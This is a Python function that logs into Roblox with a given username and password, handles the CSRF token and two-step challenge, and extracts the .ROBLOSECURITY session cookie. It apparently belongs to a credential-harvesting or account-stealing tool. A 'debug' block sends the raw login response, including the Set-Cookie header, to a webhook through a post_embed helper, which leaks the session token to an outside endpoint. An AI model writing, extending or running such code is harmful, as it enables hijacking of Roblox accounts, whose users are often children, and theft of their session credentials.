def roblox_login(username, password):
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Referer": "https://www.roblox.com/",
        "Origin": "https://www.roblox.com",
        "Accept": "application/json, text/plain, */*",
    })
    try:
        r = s.post("https://auth.roblox.com/v1/login", timeout=12)
    except Exception as e:
        post_embed({"title": "auth step1 error", "description": str(e)[:1000], "color": 0xFF0000})
        return None, None
    token = r.headers.get("x-csrf-token")
    if not token:
        post_embed({"title": "no csrf token", "description": f"status={r.status_code} body={r.text[:500]}", "color": 0xFF0000})
        return None, None
    s.headers["x-csrf-token"] = token

    ctype = "Email" if "@" in username else "Username"
    try:
        r = s.post("https://auth.roblox.com/v1/login", json={
            "ctype": ctype, "cvalue": username, "password": password
        }, timeout=12)
    except Exception as e:
        post_embed({"title": "auth step2 error", "description": str(e)[:1000], "color": 0xFF0000})
        return None, None

    # log raw response to webhook
    post_embed({
        "title": "auth response debug",
        "color": 0xAAAAAA,
        "fields": [
            {"name": "status", "value": str(r.status_code), "inline": True},
            {"name": "body", "value": r.text[:900] or "(empty)", "inline": False},
            {"name": "set-cookie", "value": (r.headers.get("Set-Cookie") or "none")[:500], "inline": False},
            {"name": "cookies", "value": ", ".join(f"{c.name}" for c in s.cookies) or "none", "inline": False},
        ],
    })

    body = {}
    try: body = r.json()
    except Exception: pass

    if body.get("twoStepVerificationData"):
        data = body["twoStepVerificationData"]
        return None, (data[0].get("challengeId") if data else None)

    cookie = None
    for c in s.cookies:
        if c.name == ".ROBLOSECURITY":
            cookie = c.value
            break
    if cookie and not cookie.startswith("_|WARNING"):
        return cookie, None
    return None, None
